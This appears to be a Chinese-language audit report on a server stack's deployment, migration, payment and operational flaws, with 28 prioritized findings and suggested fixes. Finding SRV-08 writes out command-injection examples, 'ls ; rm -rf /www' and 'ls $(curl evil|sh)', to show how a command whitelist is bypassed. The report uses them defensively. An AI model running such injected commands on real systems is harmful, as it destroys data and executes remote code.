# server-stack 审计报告

> scope：`audit/full-scan-2026-12-05/scopes/server-stack.txt`（726 个文件）
> 审计对象：server/（FastAPI 站点 + 多租户 + 计费 + 市场 + 管理台 + DB/migrations + tests）、workbench/（FastAPI+React）、mobile/、deploy/（宝塔/nginx/备份/冒烟）、installer/、plugins/、tools/、mcp/、btpanel-mcp/
> 只读审计：未修改任何仓库文件；未运行 cargo/npm/pytest/verify.sh/构建；未执行任何 git 写操作；未 kill 任何进程。本报告是唯一写入的文件。

## 1. 范围与方法

### 1.1 覆盖数字（726 = 53 deep + 41 medium + 563 scan-only，其中 69 个为二进制/生成物只核验类型与尺寸）

| 档位 | 数量 | 依据 |
|---|---|---|
| deep（完整读过关键逻辑） | **53** | 逐个 read 全文：server/app/{main,db,config,auth,security,envfile,audit,site_migrate,finance_api}.py、multitenant/{db,payments,wechat_pay}.py、scripts/migrate.py、tests/conftest.py、server/conftest.py；deploy/baota/{install,start,stop,backup,smoke}.sh + scripts/{backup_db,port_probe,spawn_server,stop_server,render_nginx,bootstrap_auth,smoke_license}.py + build_package.py + requirements.txt + .env.example；deploy/portable/build_portable.py；workbench/{core_bridge,api,agentloop,security,config,_compat}.py + packaging/{check_version_sync,package_workbench}.py + office/__init__.py + frontend/src/registry.ts；mobile/android/{sdk-debug.py,build.gradle}；installer/build.ps1；btpanel-mcp/{code_check.py,mcp_server 关键段}；tools/dsh-host/host.mjs；migrations 005/016 |
| medium（读过接口/结构/关键段） | **41** | server/app/multitenant/api.py（180-390、880-1060 段）、gateway/api.py、license_api.py、commerce/api.py、admin_ops.py、official_mcp/http_api.py、marketplace/{api,service}.py（上传/回调/版本段）、sqlcompat.py、server/scripts/migrate_mysql.py、billing/tier_gate.py；installer/Marguerite.Setup/{MainWindow.xaml.cs, Services/InstallerRunner.cs}（关键段）；mobile/android/{README,ACCEPTANCE}.md；deploy/baota/{DEPLOY.md 1-60 行}、plugins/manifests/*.json（21 份结构核验） |
| scan-only（仅机器扫描/目录级判断） | **563** | 其余 .py/.tsx/.kt/.css/.js/html 仅做 grep 命中、行数统计、wiring 检索；含 server/app 的 guardian/(30 文件)、governance/(4)、ecosystem/、billing/(12)、stock_research/(8)、official_mcp 剩余；workbench frontend 31 个 tsx；mobile 72 个 .kt；installer 15 个 .cs/.xaml 的其余部分 |
| 未读（二进制/生成物） | 69 | 28 wheels、12 zip、8 pdf、5 jpg、5 svg、3 png、2 ico、2 jsonl、1 jar、1 mp4、1 csv、package-lock.json（2521 行）——只核验存在性/尺寸/类型，未解包（唯一例外：为核对依赖一致性读取了 wheels 的文件名，未读 wheel 内容） |

文件分布（scope 内）：server/app 222、server/tests 108、mobile/android 97、workbench/backend 59、workbench/frontend 53、deploy/baota 51、installer 32、plugins/manifests 21 + examples 19、server/uploads 20、server/scripts 11、btpanel-mcp 12、workbench/packaging 3、mcp/activation 2。

### 1.2 手法
- read 全文/分段；grep 批量找 stub/TODO/except-pass/subprocess/eval/retention/rate-limit/wiring；PowerShell 只读统计（行数、依赖 pin vs wheels 对账、schema 副本哈希、git ls-files）。
- git status --porcelain -- server workbench mobile deploy installer plugins tools mcp btpanel-mcp：**88 条**未提交改动（M 51 / ?? 37），其中新增 server/app/{official_mcp,stock_research}/、迁移 014/015/016、mobile 的 20+ 新 Kotlin 文件与 mcp/ 运行时日志。
- 未使用 codegraph（该 workspace 无索引；本 scope 主要问题是部署/配置/接线，跨语言文本检索更直接）。

## 2. 结论摘要（按严重度）

1. **离线部署包当前装不上**：deploy/baota/requirements.txt 的 12 个 pin 与随包 wheels/ 不符（11 个版本不同 + sniffio 完全缺失），install.sh 的 pip --no-index --find-links wheels -r requirements.txt 必然失败（SRV-01）。
2. **MySQL 迁移不原子**：005/013 用「建新表→拷数据→DROP→RENAME」重建账本表，而 MySQL DDL 隐式提交、Database.migrate 只对 SQLite 做回滚与外键校验；崩在窗口内会让站点永久起不来且配额账本表消失（SRV-02）。
3. **健康检查不真实**：/api/health 只 SELECT 1。PostgreSQL 部署下站点层根本不迁移（只 warning）、MARGUERITE_AUTO_MIGRATE=false（文档自称"运维自管库结构"模式）会把 gateway_db 置 None → gateway/commerce/market/eco/mcp 全线 500/503，而 health 仍 200 ok（SRV-03）。
4. **每个请求一条新连接 + 每次连接都设 WAL**：无连接池，PRAGMA journal_mode=WAL 在每次建连时执行（高并发下会 database is locked）；MySQL 下等于每请求一次 TCP 握手（SRV-04）。
5. **MySQL 生产没有备份**：backup.sh 依赖的 backup_db.py 只接受 sqlite:///，MySQL 部署下备份脚本直接失败退出（SRV-05）。
6. **微信渠道退款必失败**：v3 退款接口的必填 out_refund_no 未发送；且渠道调用在事务外，成功后退款落库失败可导致重复退款（SRV-06）。
7. **生产默认不是"生产"**：宝塔包 .env.example 不含 MARGUERITE_ENV，按包安装的站点 production_mode()==False → 未验证邮箱可下单、沙箱支付不被拦（后者还需 SANDBOX_PAYMENT_SECRET 已配）（SRV-07）。
8. **btpanel-mcp 的写/删/执行门禁可绕**：baota_file_delete 无任何确认门；baota_exec 白名单是 startswith("ls ")（ls; rm -rf /www 通过）；写前校验可被 BAOTA_SKIP_CODE_CHECK=1 关闭（SRV-08）。
9. **整块能力没接线**：server 的 script_batch/repo_wiki/harness/multitenant/quality.py，workbench 的 drama/ 与 office/ —— 全仓非测试引用数均为 0，既无路由也无 CLI（SRV-12、SRV-13）。
10. **部署文档与代码相反**：DEPLOY.md 把 native 指纹/技能门禁写成"任何一条红都拒绝打包"，而 build_package.py 用 PAYLOAD_INCLUDES_PYENGINE=False 把整套原生门禁跳过；同文件还声称 wheels 含 Windows 轮子，实际 28 个 wheel 全是 manylinux/py3-none（SRV-14）。

## 3. 发现清单

| ID | 严重度 | 类别 | 位置 | 证据 | 对长期运行的影响 | 建议修复 |
|---|---|---|---|---|---|---|
| SRV-01 | P1 | 部署阻断 | deploy/baota/requirements.txt:1-20、deploy/baota/install.sh:17、deploy/baota/wheels/ | 逐条对账：fastapi 0.115.0→wheel 只有 0.159.1；starlette 0.38.6→1.9.0；pydantic 2.12.5→2.14.1；pydantic-core 2.41.5→2.50.1；annotated-types 0.7.0→0.8.0；typing-extensions 4.15.0→4.16.0；typing-inspection 0.4.2→0.4.5；anyio 4.12.1→4.16.0；uvicorn 0.30.0→0.54.0；click 8.5.0→8.5.1；cffi 2.0.0→2.1.1；pycparser 2.23→3.12；**sniffio==1.3.1 在 28 个 wheel 里完全不存在**。install.sh:17 用 --no-index | 新机离线安装 100% 失败，上线卡在第一步；且 requirements 还漏了 segno（二维码 503）、PyMySQL（MySQL 目标）、tzdata | 用 server/requirements.txt 的 pin 重新 pip download；或改 requirements 指向实际 wheel 版本；把「requirements ↔ wheels 对账」脚本化进 gate |
| SRV-02 | P1 | 数据/迁移 | server/app/multitenant/db.py:386-411、migrations/005_quota_ledger_negative_consumed.sql:43-45、migrations/013_balance_floor_zero.sql:54-56 | migrate() 只在 dialect=="sqlite" 时 PRAGMA foreign_key_check 并靠 BEGIN IMMEDIATE 回滚（db.py:386-411，注释 db.py:200-201 自认 MySQL 无等价校验）。005/013 是 DROP TABLE mt_quota_ledger + ALTER TABLE _new RENAME，MySQL 每条 DDL 隐式提交；sqlcompat.py:524-531 对 ALTER 原样透传 | 崩溃/断电落在 DROP 与 RENAME 之间 → 下次启动 INSERT INTO _new SELECT FROM mt_quota_ledger 报表不存在 → 站点**永久起不来**，账本只剩在 _new 表里且无代码路径可恢复 | MySQL 上禁用 drop+rename 重建（改 ALTER ... DROP/ADD CHECK 或影子表双写切换）；迁移前强制 mysqldump 快照；启动时校验 mt_schema_migrations 与实际表的一致性 |
| SRV-03 | P1 | 可用性/可观测 | server/app/main.py:365-376、main.py:213-224、main.py:303-318、gateway/api.py:56-60、commerce/api.py:25-29、admin_ops.py:41-45、official_mcp/http_api.py:72-80 | health 仅 SELECT 1；PostgreSQL 分支只 logging.warning("站点层/市场层未迁移") 后 return（main.py:213-224）；auto_migrate=False 时 app.state.gateway_db=None（main.py:318），而各处 _db() 对 None 直接 500/503 | 运维看到 status=ok, db=ok 会以为站点健康，实际可能是「站点 API 全 500」或「网关/商店/市场/MCP 全不可用」；监控、宝塔健康检查、smoke 全被这个 200 骗过 | health 增加：必需表存在性（复用 site_migrate.missing_tables）、mt_schema_migrations 版本齐备、gateway/market/eco 表抽查、uploads 可写、磁盘余量；不健康时 503 并列出缺失项 |
| SRV-04 | P1 | 连接/并发 | server/app/db.py:28-37、server/app/multitenant/db.py:309-320、main.py:510+535、main.py:811-825 | 每请求 connect() 新建 sqlite/PyMySQL 连接（无池）；每次建连执行 PRAGMA journal_mode=WAL（db.py:34、multitenant/db.py:319）。asset_download 一个请求开 2 条；admin_surface_gate 对每个 /api/admin/* 都 lookup_admin_identity → 又一条（auth.py:159） | WAL pragma 需短暂持锁，写高峰下会抛 database is locked（被当 500）；MySQL 下每请求一次 TCP+认证，连接数随并发线性涨，容易打满 max_connections | 引入连接池（sqlite per-thread 长连接；MySQL 用 pool）；journal_mode=WAL 移到一次性初始化/迁移；合并同请求内的多条连接 |
| SRV-05 | P1 | 备份/恢复 | deploy/baota/scripts/backup_db.py:16-24、deploy/baota/backup.sh:11、server/app/db.py:21-25 | sqlite_path() 只接受 sqlite:/// 前缀，否则 ValueError("当前函数仅支持 sqlite:///绝对路径")；backup.sh 有 set -euo pipefail → 整条备份链失败 | 按 server/scripts/migrate_mysql.py 切到 MySQL 的部署**没有任何备份产物**，cron 只在日志里失败；误删/迁移失败无法恢复 | 增加 mysqldump --single-transaction 分支；MySQL 下明确报错并打一条可告警结论行；backup.sh 把失败写进 backups/last-error 供健康检查读取 |
| SRV-06 | P1 | 支付 | server/app/multitenant/wechat_pay.py:164-176、server/app/multitenant/payments.py:494-510 | refund() 的 payload 只有 out_trade_no/amount/reason，**没有微信 v3 必填的 out_refund_no**（也不传 notify_url）；refund_via_channel 先在 self.db.connection() 读单，再在事务外调渠道，最后另起事务 _mark_refunded | 生产退款被渠道拒绝（400 PARAM_ERROR），只能人工线下退；若补上 out_refund_no 而仍"先退款后落库"，落库失败重试会**重复退款** | 加 out_refund_no=rf-{order_id} 并持久化（唯一键）以支持幂等重试；先落"退款处理中"再调渠道，回调/查询对账后置终态 |
| SRV-07 | P1 | 配置/安全默认值 | deploy/baota/.env.example:1-33、server/app/config.py:61-67,94-97、deploy/portable/build_portable.py:88-97 | 宝塔 .env.example 33 行里没有 MARGUERITE_ENV（portable 打包时才追加 MARGUERITE_ENV=staging）。production_mode() 只在显式 production/prod 时为真；email_verification_required() 未设置时回落到 production_mode() | 按宝塔包装出的站点：未验证邮箱可下单/授权/绑设备；沙箱支付不被 production_mode 拦（仅靠 SANDBOX_PAYMENT_SECRET 为空才 503——运维为联调填过就长期敞开） | .env.example 显式写 MARGUERITE_ENV=production 并注释 staging 用法；启动时若有公网域名但非 production 直接 error 日志 + health 降级 |
| SRV-08 | P1 | 安全/破坏性 | btpanel-mcp/btpanel_mcp/mcp_server.py:34-42,208-216,265-280、code_check.py:223-225 | baota_file_delete 只校验 path 非空就 api.delete_file(path)，无 confirm 门（对比 _h_exec 有 confirm_exec）；_is_exec_allowed 允许 c=="ls" 或 c.startswith("ls ") → ls ; rm -rf /www、ls $(curl evil\|sh) 全通过；skip_code_check() 由 BAOTA_SKIP_CODE_CHECK 直接放行 | 接给 LLM 后一次误调用即可删生产文件；"只读白名单"实际是任意命令执行（需 BAOTA_CONFIRM_EXEC=true，但一旦开启就再无约束） | 删除/写入加二次确认 + 路径前缀白名单（只允许站点根）；exec 改 shlex.split 后校验 argv[0] ∈ 白名单且拒绝 ; \| & $() 反引号换行；去掉可关闭的代码校验 |
| SRV-09 | P2 | 长期运行/磁盘 | server/app/relay.py:137,1161、server/app/main.py:535-540、audit.py:53-70、auth.py:324-346 | AUDIT_RETENTION_DAYS=90 只在 /relay/status 回显，全仓无按时间清理的作业（grep retention/prune/purge/VACUUM 仅命中 desktop_license.py:143 与 ecosystem/db.py:72）；downloads、asset_access_audit、admin_audit、mt_payment_events、mt_usage_events、mt_metering_ledger 只增不删 | 运营 1–2 年后审计/下载/计量表成最大对象，备份体积与查询延迟同步恶化；对外宣称保留 90 天属**不实声明** | 增加每日清理任务（归档冷表，保留期可配），或把 audit_retention_days 改成"未实施"并如实标注；downloads 按月聚合 |
| SRV-10 | P2 | 阻塞/上传 | server/app/main.py:549-603（scan_bundle 在 async def 里）、security.py:47-74、marketplace/api.py:522,334-351 | 上传端点是 async def，但 scan_bundle(path)（解压扫描至 MAX_UNCOMPRESSED_BYTES=2GiB，security.py:9,60-70）与 _validate_bundle（2GiB，marketplace/api.py:326）都是同步 CPU/IO 循环，直接跑在事件循环上 | deploy/baota/start.sh:42 起的是单 worker uvicorn：一个 200MB zip 上传或压缩炸弹会让**全站**（含 health、支付回调）卡住数十秒到数分钟 | await run_in_threadpool(scan_bundle, path)；或上传先落临时区、扫描放后台队列（带状态查询），完成再入库 |
| SRV-11 | P2 | 日志/磁盘 | deploy/baota/start.sh:36-37,42 | nohup "$PY" -m uvicorn ... >> "$ROOT/logs/server.log" 2>&1 &，无 rotatelogs/logrotate、无大小上限；log_since_start() 用 tail -c 反查也说明该文件会一直变大 | 长期运行 server.log 无限增长（含每请求访问日志），最终撑满磁盘；磁盘满时 SQLite 写入失败、站点整体不可用 | start.sh 增加按天/按 100MB 切分（logrotate 或 RotatingFileHandler）；health 加"磁盘余量 < 10%"降级 |
| SRV-12 | P2 | 未接线 | server/app/script_batch/runner.py(151)、repo_wiki/{cards,scan}.py(250)、harness/{attribution,coverage,handover,phases}.py(约 280)、multitenant/quality.py(96) | 精确检索 script_batch / repo_wiki / app\.harness / from .quality import 在 server/ 下的**非测试命中数=0**（各自只有自身文件或 tests 命中）；main.py:715-794 的 include_router 清单里也没有 | 四块能力（批量脚本执行、仓库 wiki 抓取、交付 harness 归因/覆盖率、质量预算标定）永不可达；quality.py 操作的 mtq_* 表由迁移创建却永远空着，对账/审计会误判"无数据" | 要么挂路由（script_batch 需限权+资源限制），要么删掉并在文档写明"未接线"；quality.py 至少接一个 /admin 只读视图，否则别建 mtq_* 表 |
| SRV-13 | P2 | 未接线 | workbench/backend/marguerite_workbench/drama/（794 行 + 227 行测试）、office/（4 模块 + 142 行测试） | drama 全仓命中 20 处，其中 12 处在自身包内、8 处在 tests/test_drama_episode.py；office 的外部引用只有 tests/test_office_forms.py:10,17,18。workbench/api.py 全文无 /drama、/office 路由，cli.py 无对应子命令，frontend/src/registry.ts:55-92 的 14 个面板无 drama/office | 两条 PRD 承诺线（剧集/剧本/投递；Office 模板填充/表单 schema/PPT 门禁）**代码在、产品里点不到**；package_workbench.py:102 会把它们一起塞进发行包（增加体积与攻击面）却无入口 | 接 /api/drama/* + /api/office/*（或在 cli.py 挂子命令）并在 SPA 注册面板；短期至少从发行包排除并在 README 注明未接线 |
| SRV-14 | P2 | 文档/门禁失真 | deploy/baota/DEPLOY.md:18,25-50、deploy/baota/build_package.py:37,272-277,309-316 | DEPLOY.md 写"build_package.py 在写 ZIP 之前会跑门禁，任何一条红都直接拒绝打包（没有绕行开关）"并给出退出码 2/4 对照表；但代码 PAYLOAD_INCLUDES_PYENGINE = False（:37）→ :309-316 直接跳过 check_native_freshness()，输出 pyengine_in_payload=false / native_freshness=not_applicable（:272-277）。同一节还称 wheels 含"CP311/CP314 Windows x86_64"，实际 28 个 wheel 全是 manylinux2014/py3-none | 运维按 DEPLOY.md 核对发布包**得不到它承诺的任何 gating 读数**（pyd_stale=0 … skills=102/102/102 不会出现），也无法判断发布是否可信；Windows 离线安装不可用却写在文档里 | 二者取一：恢复原生门禁（PAYLOAD_INCLUDES_PYENGINE 改成真实探测），或把 DEPLOY.md §1.1 整节改成"网站包不做原生门禁"并删掉退出码表；wheels 平台清单按实际重写 |
| SRV-15 | P2 | 打包/环境破坏 | deploy/portable/build_portable.py:190-228（生成的 install-baota.sh）、:272-279（生成的 stop.bat） | install-baota.sh：cp -a "$ROOT/." "$TARGET/" → bash install.sh → systemctl enable --now。对**已在运行**的部署重复执行时文件被原地覆盖，而 enable --now 对 active 服务是 no-op；stop.bat：netstat -ano \| findstr ":18800" \| taskkill /PID %%p /F | 升级后出现"文件新、进程旧"的混合态（迁移已跑、代码未生效），最难排查的一类故障；stop.bat 会强杀任何占用 18800 的进程（不限于 Marguerite），共用机器上等于破坏别人的服务 | install-baota.sh 改为 systemctl stop → 同步文件 → migrate → systemctl restart，覆盖前备份 data/ uploads/ .env；stop.bat 改按 server.pid + 端口双重校验（照 deploy/baota/stop.sh） |
| SRV-16 | P2 | 冒烟/数据污染 | deploy/baota/smoke.sh:32-37、deploy/baota/scripts/smoke_license.py:41-56 | smoke 会真实 POST /api/admin/users（随机邮箱 + 固定口令 smoke-only-password）→ /api/license/activate → 拿 14 天 personal_commercial 权益；全程无清理。check stats 依赖 ADMIN_TOKEN（生产建议留空，main.py:327-331），payment-unconfigured 硬编码期望 503（配好支付后必红） | 每次冒烟在生产库留下一个可登录账号 + 一条授权 + 一个激活令牌；加固过的生产跑 smoke 得到**假红**，从而被运维忽略（冒烟失去意义） | 冒烟改只读断言 + --dry-run 清理钩子；创建类用例收进 --with-writes；按环境跳过 payment/stats 断言并把"跳过"计入 SKIPPED 而非 FAIL |
| SRV-17 | P2 | 并发/限额 | deploy/portable/build_portable.py:211,364（--workers 2）、server/app/official_mcp/keys.py:4、gateway/auth.py:21-26、billing/tier_gate.py:19、deploy/baota/start.sh:42（单 worker） | keys.py 文档自认"RPM 是进程内滑动窗口：部署多个 worker/多台主机时，各进程分别计数"；gateway/auth.py:_RPM_WINDOWS、tier_gate._ACTIVE_LOCK（并发额度）同为进程内状态。systemd 与 portable 单元写死 --workers 2，而 baota/start.sh 是 1 个 worker | 同一部署在两种启动方式下限额相差 2 倍；换启动方式后用户可用 RPM/并发静默变化；两个 worker 还会在启动时并发跑 create_app() 的迁移（见 SRV-18） | RPM/并发计数放 DB 或 Redis（gw_api_keys 已有表可扩展）；至少统一 worker 数并在文档写明"限额按进程计"；迁移加分布式锁或只在部署钩子里跑 |
| SRV-18 | P2 | 启动/迁移竞态 | server/app/main.py:301-306,941、multitenant/db.py:386-411 | app = create_app() 在模块导入期执行（main.py:941），create_app() 立刻 _run_startup_migrations（:305-306）。任何 import app.main 的进程（uvicorn worker、scripts/gateway_smoke.py、测试）都会跑全量迁移；Database.migrate 用 BEGIN IMMEDIATE（SQLite）等待，busy_timeout=30s（main.py:50） | --workers 2 时两个 worker 同时迁移：一个等锁，若迁移总耗时 > 30s（大库/慢盘/MySQL 抖动）第二个 worker 直接抛 database is locked 退出 → systemd Restart=always 进入重启循环；迁移失败时进程**完全起不来**（无只读降级） | 迁移从 import 期移到启动钩子并加锁（DB 行锁或 BEGIN EXCLUSIVE）；失败时允许"只读 + health 503"启动而不是进程直接死 |
| SRV-19 | P2 | 磁盘/上传 | server/app/marketplace/api.py:495-533,536-573,995-996 | 版本包写到 market_upload_dir/product_id/versions/{version}.zip，materials 写到 .../materials/{kind}{suffix}；全仓无删除/覆盖/配额逻辑（_store_upload 只按单文件 MAX_UPLOAD_BYTES 限），旧版本与历史材料永久保留；下载侧只做 root not in path.parents 校验（:995-1000） | 作者每发一版就多一个 ≤200MB 的 zip，长期运营后市场目录无上限增长；备份（含 uploads）随之膨胀，单次备份窗口越来越长 | 版本表加 retained 标记 + 定时清理非当前/非最近 N 版；MARKET_UPLOAD_DIR 加总量配额与用量指标进 health/admin |
| SRV-20 | P2 | 校验顺序 | server/app/marketplace/api.py:516-533 | version = str(meta.get("version","")) 未校验就用于拼路径 f"{version}.zip"（:517），VERSION_RE 只在 service.record_version（service.py:528-530）里校验；越界路径靠 relative_to() 抛错 → except: target.unlink() 兜底 | 在"校验失败前"已完成一次任意路径（限 .zip）的排他创建再删除；若 unlink 失败会留下垃圾文件。属"先用后验"的危险顺序 | 拼路径前用 VERSION_RE + 拒绝 .. 校验 version；再用 safe_resolve 卡一次目标路径 |
| SRV-21 | P2 | 计费可信 | server/app/multitenant/api.py:966-980 | 原样引用代码内 TODO："TODO(#14 客户端自报用量)：当前 amount 完全由客户端上报，服务端无法核验真实用量。" | 用户可低报用量（只影响自己 org 的额度），平台侧无法对账；属计费体系结构性缺口而非 bug | 按注释路线落 API Key 网关计量；在此之前把该缺口写进对外文档与后台提示（当前只在代码注释里） |
| SRV-22 | P2 | 破坏性/运维 | server/scripts/migrate_mysql.py:304-342 | cmd_rollback 在 --restart 时直接 subprocess.run(["systemctl","restart","marguerite"])，且回滚步骤硬编码 /opt/marguerite/server/data/site.db 与 deploy/baota 的 /www/wwwroot 布局不一致 | 按宝塔包安装的站点路径是 /www/wwwroot/marguerite-site；照回滚指引操作会指到不存在的路径，且 --restart 会在未备份时重启生产 | 回滚打印的路径从 DATABASE_URL/环境推导；--restart 前强制 --confirm 并打印将要执行的确切命令 |
| SRV-23 | P2 | 沙箱/越权 | workbench/backend/marguerite_workbench/api.py:71-95、config.py:34-38、security.py:25-58 | workbench 全站无鉴权（无 token/session 依赖）；workspace_root() 默认 Path.cwd()；safe_resolve 只保证"在 root 内"。api.py:391-425 的 /api/llmlab/forward 里 dim/n_layers/block_size 无上限 | 从 home 目录启动时"沙箱"就是整个 home；同机任意进程可读写其中文件、可让 forward 分配巨型张量打爆内存。仅监听 127.0.0.1 限制危害 | 默认 workspace 改 <data_dir>/workspace；启动时若 workspace 是 home/盘符根则告警；llmlab 参数加上限（dim≤512、n_layers≤8、block_size≤512） |
| SRV-24 | P2 | 跨进程写库 | workbench/backend/marguerite_workbench/core_bridge.py:133-145,194-211,213-227,464-475,545-555 | 规划即"物理桥接"：CREATE TABLE IF NOT EXISTS memory_items（:133-145）→ INSERT OR REPLACE（:194-211）→ 超容量 DELETE 最旧行（:213-227）。"这是不是核心库"的判据只是表名有交集（_CORE_TABLE_HINTS 含 sessions/files/chunks，:71），而 sessions 表在几乎任何会话库里都存在 | 可能认错库（把 workbench 记忆写进核心的 sessions.db），并用核心不知道的 capacity 规则**删除核心的行**；若核心库已有 schema 不同的 memory_items，IF NOT EXISTS 会静默沿用旧表 → 插入报错 | 用核心自己的 schema 版本/指纹判定（而非表名交集）；用独立表名（wb_memory_items）或独立库；容量淘汰只在自有表上做 |
| SRV-25 | P2 | 版本/文档漂移 | mobile/android/build.gradle:62-63、mobile/android/README.md:1、mobile/android/ACCEPTANCE.md:22、mobile/android/sdk-debug.py:75 | build.gradle 为 versionCode 11 / versionName '2.0.0'（未提交改动）；README 标题写"1.4.0"；ACCEPTANCE 记录的是 versionCode 9 / 1.4.0 的 APK 验收证据。sdk-debug.py:75 仍 root.glob('src/main/java/**/*.java')，而 src/main/java 下已全是 .kt | 现有"Release 验收对照表"对不上当前代码树（没有 2.0.0 的验收），发布依据失效；仓库内那条"离线 APK 构建"脚本早已不能构建当前 App（无 .java 可编译） | 升版本号时同步改 README/ACCEPTANCE 并重跑验收；删除或重写 sdk-debug.py（当前唯一可用构建路径是 gradle） |
| SRV-26 | P2 | 仓库卫生 | server/uploads/*（20 个文件）、mcp/activation/*.jsonl | git ls-files server/uploads = **20**（合计 <1MB 的测试 zip/pdf，正是运行时 UPLOAD_DIR）；mcp/activation/ 是 2026-12-03 的 DSH 会话激活日志（4.3KB/79.8KB），git status 显示为未跟踪 ?? mcp/ | 测试夹具与真实运营上传混在同一目录：备份会带上它们，未来做"清理 uploads"时无法区分；运行时日志落在仓库树里，容易被 git add -A 误提交 | 测试夹具移出 server/uploads（用 tmp 目录）；mcp/ 加进 .gitignore 或移到 artifacts/ |
| SRV-27 | P3 | 重复实现 | deploy/baota/scripts/spawn_server.py vs server/scripts/spawn_server.py；deploy/baota/db/schema.sql vs server/db/schema.sql；deploy/baota/VERSION | spawn_server.py 两份仅"魔法数字→具名常量"差异（Compare-Object 16 行，行为等价）；db/schema.sql 两份**内容不同**（10,183B vs 7,717B）且打包路径 build_package.py:318-324 只复制 server/db，deploy/baota/db 是死副本；deploy/baota/VERSION 也不被 SUPPORT_FILES 使用 | 下一个人改 deploy/baota/db/schema.sql 会完全无效（甚至误以为改了建表），典型"改错文件"陷阱 | 删掉 deploy/baota/db/、deploy/baota/VERSION 与 deploy/baota/scripts/spawn_server.py；README 指明唯一真源 |
| SRV-28 | P3 | 已声明缺口 | server/app/governance/{router.py:250,679,engine.py:181,__init__.py:21-23}、guardian/adapters.py:171-207 | grep 到多处"诚实占位"与"L1 自动扫描代码尚未实现"；三个原生适配器直接 AdapterNotImplementedError | 这些是**已声明**缺口（有诚实文案），不是隐瞒；但让"闭环审计/自动扫描"类能力名不副实，长期运营会把"未实现"当"已通过" | 后台 UI 与对外文档统一显示"未接通/未实现"（已有文案，确保不被吞）；L1 扫描排进 roadmap 或降低宣称 |

> 说明：表中 28 条按 P1 → P3 排序，未凑数。**本 scope 没有找到可无条件触发的 P0**（崩溃/数据损坏/安全事故）：最接近的是 SRV-02（MySQL 迁移窗口内丢表且站点起不来）与 SRV-01（离线安装必失败），二者都要求特定部署形态，故定 P1。

## 4. 半成品 / 未接线清单

| 对象 | 规模 | 证据 | 性质 |
|---|---|---|---|
| server/app/script_batch/ | 151 行 + tests/test_runner.py | 全仓非测试引用 0；main.py:715-794 无该路由 | 实现完整（ThreadPoolExecutor、并发测试）但无入口 |
| server/app/repo_wiki/ | 250 行 + 测试 | 非测试引用 0 | 仓库 wiki 抓取/卡片，无路由 |
| server/app/harness/ | 约 280 行 + 测试 | 非测试引用 0（harness 的其它命中都是 commerce 目录文案/文档） | 归因/覆盖率/交接/阶段机，无调用方 |
| server/app/multitenant/quality.py | 96 行 | "from .quality import" 命中 0（只有 quality_boundary 被 api.py:33 使用） | Q 质量预算标定；表已建（mtq_*）但永远空 |
| server/app/finance_api.py 的 5 个端点 | 460 行 | 全部 501/422 + NOT_CONNECTED（finance_api.py:337-433） | **主动诚实占位**（不是缺陷，但要知道它们对外存在） |
| workbench/.../drama/ | 794 行 + 227 行测试 | 外部引用 0；api.py 无路由；cli.py 无子命令；registry.ts 无面板 | 剧本/分集/投递队列，产品内不可达 |
| workbench/.../office/ | 4 模块 + 142 行测试 | 外部引用只有 tests；office/__init__.py 自述是 PRD 载体 | 文档表单生产线（F1/F2/F3/F4/F8）不可达 |
| workbench/frontend/src/features/* 14 面板 | — | registry.ts:77-92 的 14 条与 14 个文件一一对应 | **无遗漏**（反向核对通过，写下来是为了排除"未进菜单"） |
| 迁移 014/015/016、server/app/{official_mcp,stock_research}/ | 3 SQL + 2 包 | git status 全为 ??（未跟踪） | 本机可用、按 git 发布则缺；from-disk 打包不受影响 |
| deploy/baota/db/schema.sql、VERSION、scripts/spawn_server.py | 7.7KB 等 | 打包路径不复制（build_package.py:318-324） | 死副本（见 SRV-27） |

## 5. 长期运行稳定性专项

| 维度 | 结论 | 证据 / 说明 |
|---|---|---|
| panic / 未捕获异常 | **已缓解（Python 侧）** | 全仓无 eval/pickle/yaml.load/os.system（grep 0 命中）；ApiError + 三处 exception_handler 统一出口（main.py:333-349）；"except Exception: pass" 型静默吞异常集中在 guardian/governance 的诚实占位路径，未见吞噬支付/迁移异常（payments.py 的失败都在事务内抛出并整体回滚） |
| 崩溃后恢复 | **有风险** | 迁移失败 = 进程起不来（SRV-18）；MARGUERITE_AUTO_MIGRATE=false 时不是"只跳迁移"而是"整块 API 500"（SRV-03）；MySQL 迁移窗口内可能丢表（SRV-02） |
| 无界磁盘增长 | **有风险** | 审计/下载/计量/事件表无 retention（SRV-09）；server.log 无轮转（SRV-11）；market 版本包无清理（SRV-19）；备份保留 7 份但每份含全部 uploads（backup.sh:12,21） |
| 文件句柄/连接泄漏 | **未见问题 / 有风险** | 所有 DB 连接走 closing() 或上下文管理器（逐点核对 main.py/auth.py/audit.py/payments.py）；风险不在泄漏而在**每请求新建**（SRV-04）与 MySQL 连接数 |
| 后台任务 | **未见问题** | 无 BackgroundTasks / asyncio.create_task（grep 0）；唯一线程池是 script_batch/runner.py（未接线）与 gateway/auth.py 的 RPM 锁（短临界区） |
| 无超时阻塞调用 | **基本缓解** | 唯一外部 HTTP 调用 wechat_pay.py:65 带 timeout=10；guardian/adapters.py:160 urlopen 带 timeout；SMTP 走 smtplib 但 _open_smtp 未显式设置 timeout（**待验证**：网络挂起可能拖住请求线程；验证法：grep _open_smtp 定义并检查 smtplib.SMTP(...) 参数） |
| 重试/退避 | **有风险** | 除 finance_ledger 的乐观重试（MAX_OPTIMISTIC_RETRIES，finance_ledger.py:509,686）外，支付回调、邮件发送、MCP 交付均无退避重试；official_mcp/claims.py:352-408 有 attempts 上限但无退避 |
| 并发竞态 | **已缓解（DB 层兜底）** | 幂等/重放：mt_orders UNIQUE(org_id,user_id,idempotency_key)（001_init.sql:142）、mt_payment_events PRIMARY KEY(provider,event_id)（:153）+ 回调内 payload_hash 比对（payments.py:362-369）+ 金额/币种核对（:380-384）→ 重放与并发重复入账被 DB 约束挡住。有风险的是**跨进程内存限额**（SRV-17）与**迁移并发**（SRV-18） |
| 幂等性 | **已缓解** | 迁移用 mt_schema_migrations 版本门 + 016 的 ON CONFLICT DO NOTHING 回填；site 层 CREATE TABLE IF NOT EXISTS + seed 只允许 INSERT OR IGNORE（site_migrate.py:150-157，且 fail-closed 校验） |
| 限流 | **部分** | 登录（admin 8 次/15 分钟，auth.py:35-36；mt 用 mt_login_rate_limits，multitenant/auth.py:473-497）、网关 RPM、MCP RPM 都有；**缺失**：/api/admin/* 未授权探测（main.py:816-825 每次都查库+写审计，无速率限制）、公开 /api/campaigns、/api/assets 无速率限制 |
| 上传清理 | **缺失** | 上传失败会 unlink（main.py:595-598、marketplace/api.py:346-348,531-533），但**成功后的生命周期无清理**（SRV-19） |
